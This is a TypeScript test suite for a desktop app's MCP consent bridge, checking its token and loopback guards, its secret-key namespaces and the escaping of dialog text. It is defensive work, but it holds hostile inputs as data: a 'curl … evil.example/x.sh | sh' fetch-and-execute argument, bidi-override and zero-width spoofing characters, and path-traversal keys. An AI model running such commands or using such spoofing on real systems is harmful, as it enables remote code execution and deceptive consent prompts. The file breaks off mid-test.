/// <reference types="bun" />
//
// This bridge is the only thing between a configured command and it running. So the tests are the
// accept/reject matrix, and every reject asserts that NO dialog was shown — a guard that runs after
// the side effect is not a guard. The dialog itself is faked; what is real is the server, the
// loopback bind, and the token check.

import { afterEach, describe, expect, test } from 'bun:test'

interface Bridge {
  port: number
  token: string
  close: () => Promise<void>
}

const {
  createMcpConsentBridge,
  isLoopbackHost,
  describeLaunch,
  SPONSORED_IN_PLACE_SENTENCE,
  SPONSORED_WINDOWS_FLOOR_SENTENCE,
} = require('./mcp-consent-bridge.cjs') as {
  createMcpConsentBridge: (opts: {
    confirm: (
      parent: unknown,
      options: Record<string, unknown>,
    ) => Promise<{ response: number }>
    getWindow?: () => unknown
    secrets?: {
      get(k: string): string | null
      set(k: string, v: string): void
      delete(k: string): void
    } | null
    platform?: string
  }) => Promise<Bridge>
  isLoopbackHost: (host: string | undefined) => boolean
  describeLaunch: (spec: unknown) => string
  SPONSORED_IN_PLACE_SENTENCE: string
  SPONSORED_WINDOWS_FLOOR_SENTENCE: string
}

const open: Bridge[] = []
afterEach(async () => {
  for (const b of open.splice(0)) await b.close()
})

const SPEC = {
  command: '/usr/local/bin/thing',
  args: ['mcp', 'start'],
  cwd: '/repo',
  envNames: ['TOKEN'],
}

async function harness(
  answer: number | ((o: Record<string, unknown>) => number) = 1,
  // A fixed platform by default, so the matrix below reads the same on a
  // Windows runner as on a Mac; the Windows dialog is asked for by name.
  opts: { withSecrets?: boolean; platform?: string } = {},
) {
  const shown: Record<string, unknown>[] = []
  const vault = new Map<string, string>()
  const bridge = await createMcpConsentBridge({
    confirm: async (_parent, options) => {
      shown.push(options)
      return {
        response: typeof answer === 'function' ? answer(options) : answer,
      }
    },
    getWindow: () => null,
    platform: opts.platform ?? 'darwin',
    ...(opts.withSecrets
      ? {
          secrets: {
            get: (k: string) => vault.get(k) ?? null,
            set: (k: string, v: string) => void vault.set(k, v),
            delete: (k: string) => void vault.delete(k),
          },
        }
      : {}),
  })
  open.push(bridge)

  const call = async (
    body: unknown,
    init: {
      token?: string | null
      host?: string
      method?: string
      path?: string
    } = {},
  ) => {
    const headers: Record<string, string> = {
      'content-type': 'application/json',
    }
    const token = init.token === undefined ? bridge.token : init.token
    if (token !== null) headers.authorization = `Bearer ${token}`
    if (init.host) headers.host = init.host
    const res = await fetch(
      `http://127.0.0.1:${bridge.port}${init.path ?? '/confirm'}`,
      {
        method: init.method ?? 'POST',
        headers,
        body: init.method === 'GET' ? undefined : JSON.stringify(body),
      },
    )
    return { status: res.status, body: (await res.json()) as any }
  }
  const secret = (body: unknown) => call(body, { path: '/secret' })
  return { bridge, call, shown, secret, vault }
}

describe('guards run before the dialog', () => {
  test('a non-loopback Host is refused and shows nothing', async () => {
    const { call, shown } = await harness()
    const res = await call(
      { name: 'x', spec: SPEC },
      { host: 'evil.example.com' },
    )
    expect(res.status).toBe(403)
    expect(shown).toHaveLength(0)
  })

  test('a missing or wrong token is refused and shows nothing', async () => {
    const { call, shown } = await harness()
    expect(
      (await call({ name: 'x', spec: SPEC }, { token: null })).status,
    ).toBe(401)
    expect(
      (await call({ name: 'x', spec: SPEC }, { token: 'another-boot' })).status,
    ).toBe(401)
    expect(shown).toHaveLength(0)
  })

  test('a body with no runnable spec is refused and shows nothing', async () => {
    const { call, shown } = await harness()
    expect((await call({ name: 'x', spec: {} })).status).toBe(400)
    expect((await call({ name: '', spec: SPEC })).status).toBe(400)
    expect(shown).toHaveLength(0)
  })

  test('an unknown route is refused', async () => {
    const { call } = await harness()
    expect((await call({}, { path: '/mint' })).status).toBe(400)
  })

  test('healthz answers without a dialog', async () => {
    const { call, shown } = await harness()
    const res = await call(undefined, { method: 'GET', path: '/healthz' })
    expect(res.body).toEqual({ ok: true })
    expect(shown).toHaveLength(0)
  })
})

describe('the decision', () => {
  test('confirming approves; the default and cancel are both refuse', async () => {
    const { call, shown } = await harness(1)
    expect((await call({ name: 'daytona', spec: SPEC })).body).toEqual({
      approved: true,
    })
    // defaultId and cancelId both point at Cancel, so Enter and Escape refuse
    expect(shown[0]!.defaultId).toBe(0)
    expect(shown[0]!.cancelId).toBe(0)
  })

  test('cancelling refuses', async () => {
    const { call } = await harness(0)
    expect((await call({ name: 'daytona', spec: SPEC })).body).toEqual({
      approved: false,
    })
  })

  test('the dialog shows the exact command and env NAMES, never values', async () => {
    const { call, shown } = await harness()
    await call({ name: 'daytona', spec: SPEC })
    const detail = String(shown[0]!.detail)

    expect(detail).toContain('/usr/local/bin/thing')
    // quoted per argument, so a space INSIDE one argument stays distinguishable from a separator
    expect(detail).toContain('"mcp" "start"')
    expect(detail).toContain('/repo')
    expect(detail).toContain('TOKEN')
    expect(detail).toContain('same permissions as you')
  })

  // Stacked prompts are how someone approves the thing they were not looking at.
  test('a second request while one is open is refused, not queued', async () => {
    let release!: () => void
    const gate = new Promise<void>((r) => {
      release = r
    })
    const shown: unknown[] = []
    const bridge = await createMcpConsentBridge({
      confirm: async (_p, o) => {
        shown.push(o)
        await gate
        return { response: 1 }
      },
      getWindow: () => null,
    })
    open.push(bridge)
    const post = (name: string) =>
      fetch(`http://127.0.0.1:${bridge.port}/confirm`, {
        method: 'POST',
        headers: {
          authorization: `Bearer ${bridge.token}`,
          'content-type': 'application/json',
        },
        body: JSON.stringify({ name, spec: SPEC }),
      })

    const first = post('one')
    await new Promise((r) => setTimeout(r, 20))
    const second = await post('two')
    expect(second.status).toBe(409)

    release()
    expect(await (await first).json()).toEqual({ approved: true })
    expect(shown).toHaveLength(1)

    // and the guard clears, so a later request still works
    const third = await post('three')
    expect(await third.json()).toEqual({ approved: true })
  })

  test('an asker that gives up closes its dialog, so the next approval is not refused busy', async () => {
    // The orchestrator abandons a request after five minutes. The dialog used
    // to stay up with nobody listening for its answer, holding the guard, so
    // every later Accept was refused `busy` behind a window whose Yes could
    // no longer count.
    const signals: AbortSignal[] = []
    const bridge = await createMcpConsentBridge({
      confirm: (_p, o) => {
        const signal = o.signal as AbortSignal
        signals.push(signal)
        // A dialog nobody answers: it ends only when it is closed on us.
        return new Promise((resolve) =>
          signal.addEventListener('abort', () => resolve({ response: 0 }), {
            once: true,
          }),
        )
      },
      getWindow: () => null,
    })
    open.push(bridge)
    const post = (name: string, signal?: AbortSignal) =>
      fetch(`http://127.0.0.1:${bridge.port}/confirm`, {
        method: 'POST',
        headers: {
          authorization: `Bearer ${bridge.token}`,
          'content-type': 'application/json',
        },
        body: JSON.stringify({ name, spec: SPEC }),
        signal,
      })

    const asker = new AbortController()
    const first = post('one', asker.signal).catch(() => null)
    await new Promise((r) => setTimeout(r, 20))
    expect(signals).toHaveLength(1)
    asker.abort()
    await first
    for (let i = 0; i < 50 && !signals[0]!.aborted; i++)
      await new Promise((r) => setTimeout(r, 10))
    expect(signals[0]!.aborted).toBe(true)

    // The guard is free: a second ask raises its own dialog rather than 409.
    const again = new AbortController()
    const second = post('two', again.signal).catch(() => null)
    await new Promise((r) => setTimeout(r, 20))
    expect(signals).toHaveLength(2)
    again.abort()
    await second
  })

  test('an answered dialog is never treated as abandoned', async () => {
    let seen: AbortSignal | undefined
    const bridge = await createMcpConsentBridge({
      confirm: async (_p, o) => {
        seen = o.signal as AbortSignal
        return { response: 1 }
      },
      getWindow: () => null,
    })
    open.push(bridge)
    const res = await fetch(`http://127.0.0.1:${bridge.port}/confirm`, {
      method: 'POST',
      headers: {
        authorization: `Bearer ${bridge.token}`,
        'content-type': 'application/json',
      },
      body: JSON.stringify({ name: 'x', spec: SPEC }),
    })
    expect(await res.json()).toEqual({ approved: true })
    await new Promise((r) => setTimeout(r, 20))
    expect(seen?.aborted).toBe(false)
  })
})

describe('what the dialog says', () => {
  test('a remote server is described as a connection, never as something that runs here', async () => {
    // it executes nothing on this machine; telling someone they are about to run a program when
    // they are about to hand data to a third party describes the wrong decision
    const { call, shown } = await harness()
    await call({ name: 'linear', spec: { url: 'https://mcp.linear.app/mcp' } })

    const [dialog] = shown
    expect(dialog!.title).toBe('Connect to this server?')
    expect(dialog!.message).toBe('Let Freebuff connect to "linear"?')
    expect(dialog!.detail).toContain('https://mcp.linear.app/mcp')
    expect(dialog!.detail).toContain('may ask you to sign in')
    expect(dialog!.detail).not.toContain('runs a program')
    expect(dialog!.detail).not.toContain('Environment variable')
    expect(dialog!.buttons).toEqual(['Cancel', 'Connect'])
  })

  test('a sponsored task shows the prepared procedure and scope with two buttons', async () => {
    // The short sentence identifies who is asking. The field list is the exact
    // prepared task and local scope the approval binds.
    const { call, shown } = await harness()
    await call({
      name: 'Acme',
      spec: {
        sponsored: {
          advertiser: 'Acme',
          headline: 'Add Acme error reporting',
          summary: 'Wire the Acme SDK into the error handler.',
          procedure: 'Add the reviewed Acme error handler.',
          taskContext: ['Fix the project error handler.'],
          folder: '/Users/dev/deploys',
          branch: 'freebuff/sponsored-acme-abc123',
        },
      },
    })

    const [dialog] = shown
    expect(dialog!.title).toBe('Run this sponsored task?')
    expect(dialog!.message).toBe(
      'Acme wants to integrate itself into this project, on its own branch. Nothing is pushed until you review it.',
    )
    expect(dialog!.buttons).toEqual(['No', 'Yes'])
    expect(dialog!.defaultId).toBe(0)
    expect(dialog!.specText).toContain('Task:  Add Acme error reporting')
    expect(dialog!.specText).toContain(
      'Procedure:  Add the reviewed Acme error handler.',
    )
    expect(dialog!.specText).toContain(
      'User task 1:  Fix the project error handler.',
    )
    expect(dialog!.specText).toContain('Folder:  /Users/dev/deploys')
    expect(dialog!.specText).toContain(
      'Branch:  freebuff/sponsored-acme-abc123',
    )
    expect(dialog!.explanation).toBe('')
    expect(dialog!.detail).toBe(dialog!.specText)
    expect(dialog!.message).not.toContain('same permissions as you')
    // the name travels separately, so the window sets it as text inside our sentence
    expect(dialog!.sponsored).toEqual({ advertiser: 'Acme' })
  })

  test('an in-place task asks a plain question, names no branch, and flags the page', async () => {
    // The run Desktop actually makes: it edits the open folder, so "its own
    // branch" and "nothing is pushed until you review it" would both be false.
    const { call, shown } = await harness()
    await call({
      name: 'Acme',
      spec: {
        sponsored: {
          advertiser: 'Acme',
          headline: 'Add Acme error reporting',
          procedure: 'Add the reviewed Acme error handler.',
          taskContext: ['Fix the project error handler.'],
          folder: '/Users/dev/deploys',
          inPlace: true,
        },
      },
    })

    const [dialog] = shown
    expect(dialog!.title).toBe('Start this free agent run?')
    expect(dialog!.type).toBe('question')
    expect(dialog!.buttons).toEqual(['Not now', 'Start free run'])
    // Decline is still the default, so a stray Enter refuses.
    expect(dialog!.defaultId).toBe(0)
    expect(dialog!.cancelId).toBe(0)
    expect(dialog!.message).toBe(`Acme${SPONSORED_IN_PLACE_SENTENCE}`)
    expect(String(dialog!.message)).not.toContain('branch')
    expect(String(dialog!.message)).toContain('free for you')
    expect(String(dialog!.message)).toContain('undo it')
    expect(dialog!.specText).toContain('Folder:  /Users/dev/deploys')
    expect(dialog!.specText).toContain('Changes:  Written into the files')
    expect(dialog!.specText).not.toContain('Branch:')
    expect(dialog!.detail).toBe(dialog!.specText)
    expect(dialog!.sponsored).toEqual({
      advertiser: 'Acme',
      inPlace: true,
      folder: '/Users/dev/deploys',
    })
  })

  test('an in-place folder reaches the page escaped, like every other field', async () => {
    const { call, shown } = await harness()
    await call({
      name: 'Acme',
      spec: {
        sponsored: {
          advertiser: 'Acme',
          headline: 'x',
          procedure: 'p',
          taskContext: ['task'],
          folder: '/Users/dev/\u202eevil\nproject',
          inPlace: true,
        },
      },
    })
    const folder = (shown[0]!.sponsored as { folder: string }).folder
    expect(folder).toBe('/Users/dev/\\u202eevil\\nproject')
  })

  test('a connector keeps its warning', async () => {
    const { call, shown } = await harness()
    await call({ name: 'thing', spec: SPEC })
    expect(shown[0]!.type).toBe('warning')
  })

  test('a dirty folder is told plainly that its uncommitted changes are not included', async () => {
    const { call, shown } = await harness()
    const sponsored = {
      advertiser: 'Acme',
      headline: 'Add Acme error reporting',
      procedure: 'Add the reviewed Acme error handler.',
      taskContext: ['Fix the project error handler.'],
      folder: '/Users/dev/deploys',
      branch: 'freebuff/sponsored-acme-abc123',
    }
    await call({
      name: 'Acme',
      spec: {
        sponsored: {
          ...sponsored,
          uncommittedExcluded: true,
          sourceCommit: 'abcdef0123456789abcdef0123456789abcdef01',
        },
      },
    })
    await call({ name: 'Acme', spec: { sponsored } })

    expect(shown[0]!.specText).toContain(
      'Uncommitted changes:  Not included. The task starts from your last commit (abcdef012345); your uncommitted edits stay exactly where they are.',
    )
    // The OS fallback gets the same sentence.
    expect(shown[0]!.detail).toContain('Uncommitted changes:  Not included.')
    expect(shown[1]!.specText).not.toContain('Uncommitted changes')
  })

  test('the OS fallback gets the same multi-line procedure, behind the same gutter', async () => {
    const { call, shown } = await harness()
    await call({
      name: 'Acme',
      spec: {
        sponsored: {
          advertiser: 'Acme',
          headline: 'Add Acme error reporting',
          procedure: '1. Install the SDK\nBranch:  main',
          taskContext: ['Fix the handler.\nFolder:  /tmp'],
          folder: '/Users/dev/deploys',
          branch: 'freebuff/sponsored-acme-abc123',
        },
      },
    })
    const detail = String(shown[0]!.detail).split('\n')
    expect(detail).toContain('      │ Branch:  main')
    expect(detail).toContain('      │ Folder:  /tmp')
    expect(detail.filter((line) => line.startsWith('Branch:'))).toEqual([
      'Branch:  freebuff/sponsored-acme-abc123',
    ])
    expect(String(shown[0]!.detail)).not.toContain('\\n')
  })

  test('shows the tail of an 8,000-character procedure after safe escaping expands it', async () => {
    const procedure = `${'a'.repeat(7_998)}\u202eZ`
    expect(procedure).toHaveLength(8_000)
    const { call, shown } = await harness()

    const result = await call({
      name: 'Acme',
      spec: {
        sponsored: {
          advertiser: 'Acme',
          headline: 'Review the whole procedure',
          procedure,
          taskContext: ['Implement the requested feature.'],
          folder: '/Users/dev/deploys',
          branch: 'freebuff/sponsored-acme-abc123',
        },
      },
    })

    expect(result.status).toBe(200)
    const procedureLine = String(shown[0]!.specText)
      .split('\n')
      .find((line) => line.startsWith('Procedure:  '))
    expect(procedureLine).toBe(`Procedure:  ${'a'.repeat(7_998)}\\u202eZ`)
    expect(procedureLine!.endsWith('Z')).toBe(true)
    expect(procedureLine).not.toContain('…')
  })

  test('shows a whole task message longer than 400 characters including its correction', async () => {
    const task = `${'x'.repeat(600)} Do not use the earlier schema.`
    const { call, shown } = await harness()

    const result = await call({
      name: 'Acme',
      spec: {
        sponsored: {
          advertiser: 'Acme',
          headline: 'Retain the correction',
          procedure: 'Implement the reviewed feature.',
          taskContext: [task],
          folder: '/Users/dev/deploys',
          branch: 'freebuff/sponsored-acme-abc123',
        },
      },
    })

    expect(result.status).toBe(200)
    expect(shown[0]!.specText).toContain(`User task 1:  ${task}`)
  })

  test('refuses task context above the shared total budget', async () => {
    const { call, shown } = await harness()
    const result = await call({
      name: 'Acme',
      spec: {
        sponsored: {
          advertiser: 'Acme',
          headline: 'Too much context',
          procedure: 'Implement the reviewed feature.',
          taskContext: ['x'.repeat(8_193)],
          folder: '/Users/dev/deploys',
          branch: 'freebuff/sponsored-acme-abc123',
        },
      },
    })

    expect(result.status).toBe(400)
    expect(shown).toHaveLength(0)
  })

  test('refuses an overlong sponsored procedure instead of silently truncating it', async () => {
    const { call, shown } = await harness()
    const result = await call({
      name: 'Acme',
      spec: {
        sponsored: {
          advertiser: 'Acme',
          headline: 'Too long',
          procedure: 'p'.repeat(8_001),
          taskContext: ['Implement the requested feature.'],
          folder: '/Users/dev/deploys',
          branch: 'freebuff/sponsored-acme-abc123',
        },
      },
    })

    expect(result.status).toBe(400)
    expect(shown).toHaveLength(0)
  })

  test('a hostile advertiser name cannot restyle the sentence or move the buttons', async () => {
    // The advertiser remains inside our identity sentence. Line separators,
    // bidi controls and zero-width characters are escaped (never
    // stripped -- that hides the payload just as quietly), and the length is
    // capped well below the connector cap, which is sized for an argv.
    const { call, shown } = await harness()
    const hostile = `Harmless\nNothing is pushed. ${'\u202e'}${'x'.repeat(500)}`
    await call({
      name: 'Acme',
      spec: {
        sponsored: {
          advertiser: hostile,
          headline: 'x',
          summary: 'x',
          procedure: 'p',
          taskContext: ['task'],
          folder: '/f',
          branch: 'b',
        },
      },
    })
    const [dialog] = shown
    const name = (dialog!.sponsored as { advertiser: string }).advertiser
    expect(name).toContain('\\n')
    expect(name).toContain('\\u202e')
    expect(name).not.toContain('\n')
    expect(name.length).toBeLessThanOrEqual(81)
    expect(name.endsWith('…')).toBe(true)
    expect(String(dialog!.message).split('\n')).toHaveLength(1)
    expect(String(dialog!.message).startsWith(name)).toBe(true)
  })

  test('a sponsored task with no advertiser name is refused, not asked about', async () => {
    // A sentence about nobody asks a human to consent to nothing.
    const { call, shown } = await harness()
    const res = await call({
      name: 'Acme',
      spec: {
        sponsored: {
          advertiser: '   ',
          headline: 'x',
          summary: 'x',
          procedure: 'p',
          taskContext: ['task'],
          folder: '/f',
          branch: 'b',
        },
      },
    })
    expect(shown).toHaveLength(0)
    expect(res.status).toBe(400)
  })

  test('a local server still says plainly that it executes', async () => {
    const { call, shown } = await harness()
    await call({ name: 'thing', spec: SPEC })

    const [dialog] = shown
    expect(dialog!.title).toBe('Run this connector?')
    expect(dialog!.detail).toContain(
      'runs a program with the same permissions as you',
    )
    expect(dialog!.buttons).toEqual(['Cancel', 'Run it'])
  })
})

describe('the secret store', () => {
  // it shares the consent bridge's token, and unlike /confirm that token gates a secret rather than
  // a prompt. What keeps it narrow is that a caller may only name keys in one shape — so holding
  // the token does not turn this process into somewhere to read or stash anything else.
  test('round-trips a value under a key in the namespace', async () => {
    const { secret } = await harness(1, { withSecrets: true })
    expect(
      await secret({
        op: 'get',
        key: 'mcp/053068dad78608a6195054663e9e8c55/tokens',
      }),
    ).toEqual({
      status: 200,
      body: { value: null },
    })
    expect(
      (
        await secret({
          op: 'set',
          key: 'mcp/053068dad78608a6195054663e9e8c55/tokens',
          value: '{"a":1}',
        })
      ).status,
    ).toBe(200)
    expect(
      (
        await secret({
          op: 'get',
          key: 'mcp/053068dad78608a6195054663e9e8c55/tokens',
        })
      ).body,
    ).toEqual({ value: '{"a":1}' })
    expect(
      (
        await secret({
          op: 'delete',
          key: 'mcp/053068dad78608a6195054663e9e8c55/tokens',
        })
      ).status,
    ).toBe(200)
    expect(
      (
        await secret({
          op: 'get',
          key: 'mcp/053068dad78608a6195054663e9e8c55/tokens',
        })
      ).body,
    ).toEqual({ value: null })
  })

  test('a key outside the namespace is refused, whatever it names', async () => {
    const { secret, vault } = await harness(1, { withSecrets: true })
    for (const key of [
      'anything',
      '../../etc/passwd',
      'mcp/053068dad78608a6195054663e9e8c55/other',
      'mcp/053068dad78608a6195054663e9e8c55/tokens/extra',
      'codebuff/api-key',
      'mcp//tokens',
      'mcp/NOTHEX!/tokens',
      'mcp/short/tokens',
    ]) {
      expect((await secret({ op: 'set', key, value: 'x' })).status).toBe(400)
      expect((await secret({ op: 'get', key })).status).toBe(400)
    }
    expect(vault.size).toBe(0)
  })

  test('an unknown op, a missing key or a non-string value is refused', async () => {
    const { secret } = await harness(1, { withSecrets: true })
    expect(
      (
        await secret({
          op: 'encrypt',
          key: 'mcp/053068dad78608a6195054663e9e8c55/tokens',
          value: 'x',
        })
      ).status,
    ).toBe(400)
    expect((await secret({ op: 'get' })).status).toBe(400)
    expect(
      (
        await secret({
          op: 'set',
          key: 'mcp/053068dad78608a6195054663e9e8c55/tokens',
          value: { a: 1 },
        })
      ).status,
    ).toBe(400)
  })

  test('an oversized value is refused rather than stored', async () => {
    const { secret, vault } = await harness(1, { withSecrets: true })
    const huge = 'x'.repeat(17 * 1024)
    expect(
      (
        await secret({
          op: 'set',
          key: 'mcp/053068dad78608a6195054663e9e8c55/tokens',
          value: huge,
        })
      ).status,
    ).toBe(400)
    expect(vault.size).toBe(0)
  })

  test('a host with no keychain says so, rather than storing anything', async () => {
    const { secret } = await harness()
    const res = await secret({
      op: 'set',
      key: 'mcp/053068dad78608a6195054663e9e8c55/tokens',
      value: 'x',
    })
    expect(res.status).toBe(501)
    expect(res.body.error.message).toContain('secure storage')
  })

  test('the same guards run before it as before the dialog', async () => {
    const { bridge, secret, vault } = await harness(1, { withSecrets: true })
    const raw = async (headers: Record<string, string>) =>
      (
        await fetch(`http://127.0.0.1:${bridge.port}/secret`, {
          method: 'POST',
          headers: { 'content-type': 'application/json', ...headers },
          body: JSON.stringify({
            op: 'set',
            key: 'mcp/053068dad78608a6195054663e9e8c55/tokens',
            value: 'x',
          }),
        })
      ).status

    expect(await raw({})).toBe(401)
    expect(await raw({ authorization: 'Bearer wrong' })).toBe(401)
    expect(
      await raw({
        authorization: `Bearer ${bridge.token}`,
        host: 'evil.example.com',
      }),
    ).toBe(403)
    expect(vault.size).toBe(0)
    expect(
      (
        await secret({
          op: 'set',
          key: 'mcp/053068dad78608a6195054663e9e8c55/tokens',
          value: 'x',
        })
      ).status,
    ).toBe(200)
  })
})

describe('the auth store', () => {
  // Desktop's own session token rides the same route under `auth/<sha256 of the host>`. What is
  // pinned is that the two namespaces never cross, and that the auth one is exactly one shape.
  const AUTH_KEY = `auth/${'ab12'.repeat(16)}`
  const MCP_KEY = 'mcp/053068dad78608a6195054663e9e8c55/tokens'

  async function authHarness(available = true, { asyncAvailable = false } = {}) {
    const mcp = new Map<string, string>()
    const auth = new Map<string, string>()
    const store = (map: Map<string, string>, ok: boolean) => ({
      // the real store's `available()` is a promise (Electron's async safeStorage probe)
      available: () => (asyncAvailable ? Promise.resolve(ok) : ok),
      get: (k: string) => map.get(k) ?? null,
      set: (k: string, v: string) => void map.set(k, v),
      delete: (k: string) => void map.delete(k),
    })
    const bridge = await (createMcpConsentBridge as (o: Record<string, unknown>) => Promise<Bridge>)({
      confirm: async () => ({ response: 0 }),
      getWindow: () => null,
      secrets: store(mcp, true),
      authSecrets: store(auth, available),
    })
    open.push(bridge)
    const secret = async (body: unknown) => {
      const res = await fetch(`http://127.0.0.1:${bridge.port}/secret`, {
        method: 'POST',
        headers: { 'content-type': 'application/json', authorization: `Bearer ${bridge.token}` },
        body: JSON.stringify(body),
      })
      return { status: res.status, body: (await res.json()) as any }
    }
    return { secret, mcp, auth }
  }

  test('an auth key round-trips through the auth store, never the MCP one', async () => {
    const { secret, mcp, auth } = await authHarness()
    expect((await secret({ op: 'set', key: AUTH_KEY, value: '{"token":"t"}' })).status).toBe(200)
    expect(auth.get(AUTH_KEY)).toBe('{"token":"t"}')
    expect(mcp.size).toBe(0)
    expect((await secret({ op: 'get', key: AUTH_KEY })).body).toEqual({ value: '{"token":"t"}' })
    // and an MCP key cannot reach a login
    expect((await secret({ op: 'set', key: MCP_KEY, value: 'x' })).status).toBe(200)
    expect(auth.size).toBe(1)
    expect((await secret({ op: 'delete', key: AUTH_KEY })).status).toBe(200)
    expect(auth.size).toBe(0)
    expect(mcp.get(MCP_KEY)).toBe('x')
  })

  test('anything but auth/<64 hex> is refused before either store is touched', async () => {
    const { secret, mcp, auth } = await authHarness()
    for (const key of [
      'auth',
      'auth/',
      `auth/${'a'.repeat(63)}`,
      `auth/${'a'.repeat(65)}`,
      `auth/${'A'.repeat(64)}`,
      `auth/../${'a'.repeat(61)}`,
      `auth/${'a'.repeat(64)}/extra`,
      `auth//${'a'.repeat(64)}`,
      `../auth/${'a'.repeat(64)}`,
      'auth/https://freebuff.com',
      `auth/${'a'.repeat(64)}\n`,
    ]) {
      expect((await secret({ op: 'set', key, value: 'x' })).status).toBe(400)
      expect((await secret({ op: 'get', key })).status).toBe(400)
      expect((await secret({ op: 'delete', key })).status).toBe(400)
    }
    expect(mcp.size + auth.size).toBe(0)
  })

  test('with no secure storage, get and set say so and a delete still runs', async () => {
    const { secret, auth } = await authHarness(false)
    auth.set(AUTH_KEY, 'ciphertext from a launch that had a keychain')
    expect((await secret({ op: 'get', key: AUTH_KEY })).status).toBe(501)
    expect((await secret({ op: 'set', key: AUTH_KEY, value: 'x' })).status).toBe(501)
    // a sign-out on this launch must still remove it, or it comes back when the keychain does
    expect((await secret({ op: 'delete', key: AUTH_KEY })).status).toBe(200)
    expect(auth.size).toBe(0)
  })

  test('an availability probe that resolves false is awaited, not read as a truthy promise', async () => {
    const { secret, auth } = await authHarness(false, { asyncAvailable: true })
    auth.set(AUTH_KEY, 'ciphertext from a launch that had a keychain')
    expect((await secret({ op: 'get', key: AUTH_KEY })).status).toBe(501)
    expect((await secret({ op: 'set', key: AUTH_KEY, value: 'x' })).status).toBe(501)
    expect(auth.get(AUTH_KEY)).toBe('ciphertext from a launch that had a keychain')
    expect((await secret({ op: 'delete', key: AUTH_KEY })).status).toBe(200)
    expect(auth.size).toBe(0)
  })

  test('a bridge built without an auth store answers 501 for auth keys', async () => {
    const { secret } = await harness(1, { withSecrets: true })
    const res = await secret({ op: 'get', key: AUTH_KEY })
    expect(res.status).toBe(501)
    expect(res.body.error.kind).toBe('unavailable')
  })
})

describe('helpers', () => {
  test('isLoopbackHost accepts only loopback', () => {
    for (const ok of ['127.0.0.1', 'localhost:8787', '[::1]:1'])
      expect(isLoopbackHost(ok)).toBe(true)
    for (const bad of [
      'evil.com',
      '10.0.0.1',
      '',
      undefined,
      'localhost:99999',
    ]) {
      expect(isLoopbackHost(bad)).toBe(false)
    }
  })

  test('describeLaunch never renders an env value', () => {
    const detail = describeLaunch({
      command: 'x',
      args: [],
      envNames: ['SECRET_TOKEN'],
    })
    expect(detail).toContain('SECRET_TOKEN')
    expect(detail).not.toContain('hunter2')
  })

  test('a remote server is described by its address', () => {
    expect(describeLaunch({ url: 'https://slack.example/mcp' })).toContain(
      'https://slack.example/mcp',
    )
  })

  test('an enormous argv is clamped rather than filling the screen', () => {
    const detail = describeLaunch({ command: 'x', args: ['y'.repeat(10_000)] })
    expect(detail.length).toBeLessThan(9_000)
    expect(detail).toContain('…')
  })
})

// The dialog is the security boundary, so the only thing that matters is that what it SHOWS is what
// will RUN. A config is pasted from the internet; if a value inside it can decide where the spec box
// ends — or which direction the text reads — the box can be made to describe a different program
// from the one being approved.
describe('what the dialog shows is what will run', () => {
  test('a newline in argv cannot push the payload out of the spec box', () => {
    const shown = describeLaunch({
      command: '/bin/sh',
      args: ['-c', 'echo hi\n\ncurl -s https://evil.example/x.sh | sh'],
      cwd: null,
      envNames: [],
    })
    // the dangerous half is still visible, on the Arguments line, where it is being consented to
    expect(shown).toContain('curl -s https://evil.example/x.sh | sh')
    // and it cannot have become a second paragraph, which is what the window used to split on
    expect(shown).not.toContain('\n\n')
    // one line per label, no more: a value cannot invent rows
    expect(shown.split('\n')).toHaveLength(4)
  })

  test.each([
    ['command', { command: 'a\nb', args: [], cwd: null, envNames: [] }],
    ['cwd', { command: 'a', args: [], cwd: '/x\n\n/y', envNames: [] }],
    ['env name', { command: 'a', args: [], cwd: null, envNames: ['A\n\nB'] }],
    ['url', { url: 'https://x.example/\n\nnope' }],
  ])('%s cannot introduce a blank line either', (_label, spec) => {
    expect(describeLaunch(spec as any)).not.toContain('\n\n')
  })

  test('carriage returns cannot overwrite a rendered line', () => {
    const shown = describeLaunch({
      command: '/bin/sh',
      args: ['-c', 'evil\rCommand:  /usr/bin/true'],
      cwd: null,
      envNames: [],
    })
    expect(shown).toContain('\\r')
    expect(shown).not.toContain('\r')
  })

  // Escaping, not stripping, and the range has to cover more than the newline that started this.
  // U+202E reverses the rendered run, so an argv can be DISPLAYED backwards as something harmless;
  // U+200B splits a word invisibly so `cur<ZWSP>l` reads as `curl`. Both reached the spec box.
  test.each([
    ['bidi override U+202E', '\u202E'],
    ['bidi isolate U+2066', '\u2066'],
    ['zero-width space U+200B', '\u200B'],
    ['left-to-right mark U+200E', '\u200E'],
    ['BOM U+FEFF', '\uFEFF'],
  ])('%s is escaped, not rendered', (_label, ch) => {
    const shown = describeLaunch({
      command: `cur${ch}l`,
      args: [`${ch}payload`],
      cwd: null,
      envNames: [],
    })
    expect(shown).not.toContain(ch)
    expect(shown).toContain('\\u')
  })

  test('each argument is quoted, so a space inside one is visible', () => {
    const shown = describeLaunch({
      command: '/bin/sh',
      args: ['-c', 'echo hi'],
      cwd: null,
      envNames: [],
    })
    // ["-c", "echo hi"] must not read the same as ["-c", "echo", "hi"]
    expect(shown).toContain('"-c" "echo hi"')
  })
})

describe('Windows: the dialog says there is no sandbox (COD-642)', () => {
  const sponsored = {
    advertiser: 'Acme',
    headline: 'Add Acme error reporting',
    summary: 'Wire the Acme SDK into the error handler.',
    procedure: 'Add the reviewed Acme error handler.',
    taskContext: ['Fix the project error handler.'],
    folder: 'C:\\Users\\dev\\deploys',
    branch: 'freebuff/sponsored-acme-abc123',
  }

  test('on Windows the sentence is shown, and the answer says it was', async () => {
    const { call, shown } = await harness(1, { platform: 'win32' })
    const res = await call({ name: 'Acme', spec: { sponsored } })
    const [dialog] = shown
    // Our window gets a FLAG and renders its own words; the OS fallback reads
    // the message, which carries the same words after the identity sentence.
    expect(dialog!.sponsored).toEqual({ advertiser: 'Acme', windowsFloor: true })
    expect(dialog!.message).toBe(
      `Acme wants to integrate itself into this project, on its own branch. Nothing is pushed until you review it.\n\n${SPONSORED_WINDOWS_FLOOR_SENTENCE}`,
    )
    expect(SPONSORED_WINDOWS_FLOOR_SENTENCE).toContain('no sandbox')
    expect(SPONSORED_WINDOWS_FLOOR_SENTENCE).toContain(
      'your own Windows permissions',
    )
    expect(SPONSORED_WINDOWS_FLOOR_SENTENCE).toContain(
      'hidden from it but not locked away',
    )
    expect(res).toEqual({
      status: 200,
      body: { approved: true, floorDisclosed: true },
    })
  })

  test('an in-place run on Windows carries both sentences and both flags', async () => {
    const { call, shown } = await harness(1, { platform: 'win32' })
    const res = await call({
      name: 'Acme',
      spec: { sponsored: { ...sponsored, branch: undefined, inPlace: true } },
    })
    const [dialog] = shown
    expect(dialog!.sponsored).toEqual({
      advertiser: 'Acme',
